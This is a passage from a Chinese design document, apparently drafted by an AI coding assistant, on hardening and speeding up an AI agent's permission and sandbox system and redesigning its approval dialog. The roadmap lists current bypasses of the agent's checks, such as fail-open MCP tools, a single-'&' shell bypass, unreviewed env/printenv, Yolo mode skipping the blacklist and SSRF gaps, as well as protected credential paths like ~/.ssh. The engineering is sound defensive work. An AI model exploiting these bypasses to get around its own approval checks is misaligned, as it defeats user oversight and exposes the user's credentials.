  - 直接复用 `self.canonical_sandbox_paths`（修复 `is_readonly_command` 重复 `canonicalize_path(sandbox)` 的低级失误）。

#### 优化 4：路径沙箱有界父目录缓存 + 快速字面量快路径（**提速 30×–100×**）
- 维护轻量线程安全 `CanonicalDirCache`（容量 256，短 TTL 如 2s 或基于目录 mtime 验证）：
  - 若目标路径不含 `..` 且为工作区下普通文件（如 `src/runtime/run.rs`），缓存命中父目录 `src/runtime` 的 canonical 路径 + 校验叶子 `symlink_metadata` 非 symlink（或仅对新父目录 `canonicalize` 一次），跳过 O(depth) 次 `realpath`；
  - 对明显以已缓存 canonical sandbox 根开头的无 `..` 路径直接做快速检验，减少 90%+ 文件系统 syscall。

#### 优化 5：彻底消灭 `run_loop` 每轮 `update_from_config` 与白名单膨胀（**消除 O(N) 退化，提速 50×+**）
- `PermissionPolicy` 持有 `policy_version: u64` + `Arc<CompiledPolicy>`；
- `run_loop` 每轮只需一次 `AtomicU64::load(Relaxed)` 对比版本号，未变更直接跳过（**~1ns**，原耗时数百微秒且泄漏内存）；
- `WhitelistManager`：
  - 用 `Arc<WhitelistEntry>` 或只返回轻量 `WhitelistHit { scope, matched_idx, use_count }` 替代每次 `entry.clone()`；
  - 维护 `earliest_expiry: Option<Instant>`（单调时钟 `Instant` 替代 `Utc::now()` syscall！）：若 `earliest_expiry.is_none()`（绝大多数 session/persistent 场景），**直接跳过 `purge_expired()` 全表扫描和所有时间系统调用**！
  - `load_persistent` 改为原子替换 persistent 分区，永不重复 `extend`。

#### 优化 6：零浪费 preflight 链路（`ToolOrchestrator` + `PermissionPolicy`）
- `check()` 使用 `path.as_slice()` 替代 `path.into_iter().collect::<Vec<_>>()`；
- `audit_record` 改为闭包/惰性格式化：当 `self.audit.is_none()` 时，**不构造任何 `format!(...)` 理由字符串**；
- `check_scoped` 直接接收已解析的 `&serde_json::Value`（而非原始 JSON 字符串），彻底消除 `build_approval_prompt` 中的二次 `serde_json::from_str`；
- `invocation_paths` 对已知内置工具走 `match tool_name` 直取字段（`read_file`/`write_file` → `args.get("path")`、`edit` → `args.get("file_path")`、`shell` → `args.get("working_dir")`、`glob` → `["path", "pattern"]`），返回 `SmallVec<[&str; 2]>`（**0 `String` 克隆、0 `Vec` 堆分配、0 全树递归**），仅对未知/MCP 工具走通用递归扫描。

#### 优化 7：异步非阻塞 `AuditLog`（**开启审计后提速 100×–500×**）
- 改为有界 `mpsc::Sender<AuditRecord>`（容量 4096）+ 独立后台写线程：
  - 热路径仅推入结构体（~80ns，无文件锁、无序列化、无 disk flush）；
  - 后台线程按批次（如每 64 条或每 200ms 或遇 `Deny`/`Ask` 关键事件立即 flush）批量序列化并写入 `BufWriter` + O(1) 轮转；
  - `Drop` / 关机时优雅排空队列确保零丢失。

### 5.3 预期可验证基准目标（写入 `core/src/perf_benchmarks.rs` 实测验收）

| 基准场景（Release 模式，10,000 次迭代均值） | 当前估算耗时 | 优化后目标耗时 | 预期加速比 |
|---|---|---|---|
| **B1**: 高频内置工具 `read_file` / `edit`（含 sandbox_paths） | ~15–40 µs | **< 150 ns** | **100×–250×** |
| **B2**: 通配/MCP/Skill 工具 `mcp__github__list_issues` / `skill_load`（5 条通配规则） | ~150–350 µs | **< 120 ns** | **1,200×–3,000×** |
| **B3**: 只读 Shell `ls -la src/`（含 50 条命令前缀 + 沙箱） | ~25–60 µs | **< 350 ns** | **100×–170×** |
| **B4**: 50 轮 Run 后带 10 条持久化白名单的 `check_scoped` | ~200–800 µs（白名单 50× 膨胀） | **< 200 ns** | **1,000×–4,000×** |
| **B5**: 开启 `AuditLog` 并发记录 1,000 次决策 | ~50–150 ms（同步 flush） | **< 0.5 ms** | **100×–300×** |

---

## 六、 Permission 弹窗与管理 UI 全面重构方案

### 6.1 当前 UI 的 8 个直观问题（已逐文件核实）

1. **视觉 Bug**：后端发 `"ReadWrite"`/`"System"`/`"Destructive"`（PascalCase），`ApprovalBlockUI.tsx:73` 拼出 `danger-ReadWrite`，但 `chat.css:1163-1166` 定义的是 `.danger-readwrite`（全小写）→ **所有风险徽章均失去背景色与文字色！**
2. **满屏原始 JSON，可读性极差**：`edit` 展示带 `\n` 转义的 `{"file_path":..., "old_string":..., "new_string":...}`；`write_file` 展示整段转义 JSON；`shell` 展示 `{"command":...}`——用户根本没法快速审查到底改了哪几行代码！
3. **5 个平铺按钮造成决策疲劳与误触风险**：`Deny Once` / `Deny Always` / `Allow Once` / `Allow Session` / `Always Allow` 五个按钮挤在一排，且 3 个 Allow 样式完全相同——用户很容易把 `Always Allow` 当成 `Allow Once` 误点！
4. **作用域完全黑盒**：点击 `Allow Session` 或 `Always Allow` 时，用户不知道将会放行什么规则（是精确这条命令？还是前缀 `cargo test *`？还是整个 `shell` 工具？）。
5. **无法"拒绝并指导 Agent"**：现实中 70% 的拒绝不是"不许做"，而是"换个命令/改另一个文件"。当前拒绝只能回一条死板错误，还顺手锁死了聊天输入框。
6. **Desktop 零键盘快捷键**：每次审批都必须伸手摸鼠标（而 Claude Code / Codex / OpenCode / TUI 都支持一键键盘确认）。
7. **多审批队列与来源不透明**：并行工具或 Subagent 触发多个审批时，看不到 `1 / 3` 队列进度，也看不到是哪个 Subagent 发起的请求。
8. **三端割裂 + Settings 无法管理规则**：Chat 弹窗 5 个按钮、Channel `ApprovalCard` 只有 3 个按钮且文案不统一、TUI 弹窗固定 `72×18` 硬截断 6 行；Settings > Permissions 只能选 5 个预设，看不到也删不掉已保存的 Whitelist / Blacklist / Sandbox / Audit Log。

---

### 6.2 新一代 Permission 弹窗设计（借鉴 Claude Code + OpenCode + Zed）

#### 1. 整体卡片视觉结构（Desktop Chat & Channel 统一复用共享组件 `<PermissionApprovalCard />`）

```text
╭─────────────────────────────────────────────────────────────────────────────╮
│ 🛡  Shell Command · System Risk       [Subagent: researcher]   [ 1 / 3 ▾ ] │
│     cwd: ~/projects/agent_core        ⚠ Outside sandbox? No · Network: Yes  │
├─────────────────────────────────────────────────────────────────────────────┤
│  $ cargo test -p agent_core --lib permission                                │
│    └─ Parsed: cargo test (1 command, no pipes/redirects, no destructive ops)│
│                                                                             │
│  [ ▼ Show raw JSON arguments ]                                              │
├─────────────────────────────────────────────────────────────────────────────┤
│  Scope if remembered:  ◉ Prefix `cargo test *`   ○ Exact command            │
├─────────────────────────────────────────────────────────────────────────────┤
│  [ Esc ] Deny  ▾    [ 💬 Deny & tell agent what to do... ]                  │
│                     [ S ] Allow for Session   [ ⏎ Allow Once (Primary) ]    │
╰─────────────────────────────────────────────────────────────────────────────╯
```

#### 2. 工具专属富预览器（取代原始 `<pre>JSON</pre>`）
| 工具类型 | 专属预览渲染 |
|---|---|
| **`edit`** | 直接复用仓库已有的 **`EditFileWidget` Diff 视图**，红删绿增行号对齐 + 顶部可点击文件路径胶囊（显示 `+12 / -4`） |
| **`write_file`** | 文件路径胶囊 + **`NEW FILE` / `OVERWRITE (existing 142 lines)`** 状态标签 + 语法高亮代码预览（可展开全文） |
| **`shell`** | 类终端深色代码块 `$ <command>` + `cwd` 标签 + AST 解析摘要（列出拆分出的子命令数、是否含重定向/管道/网络、高危词高亮） |
| **`repl`** | 语言徽章（`Python` / `Node`）+ 解释器路径胶囊（如 `.venv/bin/python`）+ 语法高亮代码预览 |
| **`webfetch`** | 高亮展示目标 **Host / URL** + HTTPS/重定向安全标记 |
| **`skill_run_script`** | 技能名 + 脚本路径 + 结构化参数键值表 |
| **`mcp__*`** | 拆解展示 `Server`（如 `github`）+ `Tool`（如 `create_issue`）+ 结构化参数键值表 + 来源警示（External MCP） |

#### 3. 动作区降噪与防误触设计（从 5 个平铺按钮 → 清晰主次 + 作用域透明化）
- **主按钮（唯一 Accent 高亮）**：`Allow Once`（快捷键 `Enter` / `Y`）— 最低权限默认安全选择；
- **次级允许（Split Button / 胶囊下拉）**：`Allow for Session`（快捷键 `S`），右侧小三角下拉展开：
  - `Allow for this Session`（作用域：`cargo test *`，本会话跨轮生效）
  - `Allow for 15 minutes`（临时提权，用完自动过期）
  - `Always Allow in this Project`（写入 `.agverse/permissions.local.toml`）
  - `Always Allow Globally`（写入 `~/.agverse/config.toml`）
  - **动态规则预览**：选项下方直接用等宽字体显示将生成的规则，如 `Rule: shell("cargo test *")`，并且允许用户切换 **`Prefix` / `Exact`** 粒度！
- **拒绝 + 引导纠偏（向 Claude Code & OpenCode 看齐）**：
  - `Deny`（快捷键 `Esc` / `N`，下拉含 `Deny Always` 永久拉黑该规则）
  - 点击 **`Tell agent instead...`**（或按 `Tab` / `F`）在卡片底部平滑展开单行输入框：用户输入 *"用 `uv run pytest` 跑，别直接用 `pytest`"* 按 Enter → 后端返回 `"Permission denied by user with guidance: 用 uv run pytest 跑，别直接用 pytest"`，Agent 立刻按新指示调整，无需浪费一轮！
- **高危等级护栏（`Destructive` 特殊保护）**：
  - 边框与顶部渐变切换为语义红（`--danger`），修复大小写 CSS class 映射（`.toLowerCase()`）；
  - **自动隐藏/禁用 `Always Allow` 与 `Allow Session`**（或收进折叠二次确认），避免手滑永久放行破坏性命令；
  - 禁止裸按 `Enter` 直接批准（要求显式点击或输入确认），防止用户连续敲回车误放行 `rm -rf`。

#### 4. 多审批队列与 TUI 同步增强
- **Desktop 队列导航**：顶部显示 `1 / 3` 徽章与 `←` / `→` 切换，若有多个同类型安全审批提供 `Allow all 3 once`；若由 Subagent 发起，显示彩色 `Subagent: <role>` 来源芯片。
- **Agent Channel 统一**：`ApprovalCard.tsx` 复用同一核心组件，补齐富预览、快捷键、`Deny with feedback` 和 `Allow Session/Project`。
- **CLI TUI (`cli/src/tui/widgets/approval.rs`)**：
  - 自适应终端宽高的动态尺寸（不再硬编码 `72×18`），支持 `j/k` 滚动查看完整 Diff/命令；
  - 增加 `edit` 彩色 unified diff 预览、显示将保存的规则预览、新增 `f` 键进入 `Deny with message` 反馈输入行。

#### 5. Settings > Permissions 升级为规则治理中心（`PermissionsTab.tsx`）
在现有 5 档预设卡片下方，新增 4 个可管理折叠面板（对标 Claude Code `/permissions` & `/sandbox`）：
1. **OS Sandbox 开关与工作区边界**：选择 `Workspace Write (Recommended)` / `Read Only` / `Off`、管理额外允许读写目录 (`sandbox_paths`)、查看受保护凭据列表（`~/.ssh`, `~/.agverse/config.toml` 等）；
2. **Active Whitelist & Rules**：分组展示 `Session` / `Project` / `Global` 白名单与自定义规则，显示命中次数 `use_count`、过期倒计时、一键删除/清空 Session 授权；
3. **Blacklist（绝对禁止）**：支持快速添加/删除永久禁止模式；
4. **Recent Audit Log**：实时拉取最近 100 条权限决策审计日志（时间、工具、风险等级、决策、命中来源），支持按 `Deny` / `Ask` / `Allow` 过滤。

---

## 七、 分阶段实施路线图

| 阶段 | 核心交付 | 验收标准 |
|---|---|---|
| **Phase 1：P0 安全止血与核心契约修复** | 修复 MCP/未知工具 fail-open、`Paranoid` 穿透、`Yolo` 绕过 Blacklist、单 `&` 绕过、移除 `env`/`printenv`/`sed`/`awk` 危险免审、修 `glob`/`repl`/`webfetch` SSRF/`Subagent` Plan mode、`AllowSession` 跨 Run 共享、`AllowPersistent`/`DenyPersistent` 真持久化 + 热更新、挂载异步 `AuditLog` | 新增 30+ 针对每个绕过场景的对抗性红队安全单测，全部通过 |
| **Phase 2：单趟 Shell 词法/AST 分析器 + 100× 性能优化** | 零分配双指针 Glob + `CompiledPolicy` 预编译索引 + 单趟 `CommandAnalysis` + `CanonicalDirCache` + 版本号热更新 + 零冗余 `format!`/JSON 解析 + 异步 `AuditLog` | 在 `core/src/perf_benchmarks.rs` 新增 `[P1]–[P5]` Release Benchmark，端到端实测 **≥ 100×** 加速 |
| **Phase 3：OS 原生沙箱与凭据隔离** | macOS Seatbelt (`sandbox-exec`) SBPL 沙箱 + Linux `bwrap`/Landlock + 敏感环境变量剥离 + 默认受保护路径 | 集成测试验证 `shell` / `repl` 物理无法写入沙箱外或读取 `~/.ssh` / 敏感环境变量 |
| **Phase 4：Permission 弹窗 UI 与治理中心重构** | 修复 `danger-badge` 大小写 bug；打造统一 `<PermissionApprovalCard />`（`edit` Diff、`write_file`/`shell`/`repl`/`mcp` 富预览、作用域预览、Deny with feedback、快捷键、队列角标、Destructive 护栏）；同步升级 Channel `ApprovalCard`、TUI `ApprovalModal` 与 Settings `PermissionsTab` | Vitest / React 组件测试 + Tauri IPC 联调 + 手动视觉验收 |

---

## 八、 待你确认的 4 个关键设计决策

在动手写代码前，希望你确认以下 4 点偏好：

1. **OS 级沙箱策略**：在 macOS 上默认对 `shell`/`repl`/`skill_run_script` 开启 `sandbox-exec`（Seatbelt，`workspace-write` 模式：允许写当前工作区与 `/tmp`，保护 `~/.ssh` / `~/.agverse/config.toml` 并剥离 API Key 环境变量），还是做成**默认开启 + 设置页一键开关**？
2. **Shell 解析器选型**：偏好 **零新增依赖的纯 Rust 递归词法/语法分析器**（编译极快、二进制零膨胀、纳秒级性能，完美支撑 100× 目标），还是引入 `tree-sitter` + `tree-sitter-bash`（C 依赖，语法覆盖最全但增加编译体积和单次微秒开销）？
3. **规则持久化存储位置**：点击 `Always Allow` 时，是否支持像 Claude Code 一样区分 **Project Local（`<workspace>/.agverse/permissions.local.toml`）** 和 **Global（`~/.agverse/config.toml`）**，还是全部统一写进 `~/.agverse/config.toml`？
4. **拒绝带反馈（Deny & Tell Agent）**：是否希望在审批弹窗内直接集成一行反馈输入框（把你的纠偏意见直接作为工具结果返回给模型），以及本次是否按 Phase 1 → 2 → 3 → 4 一次性完整落地？
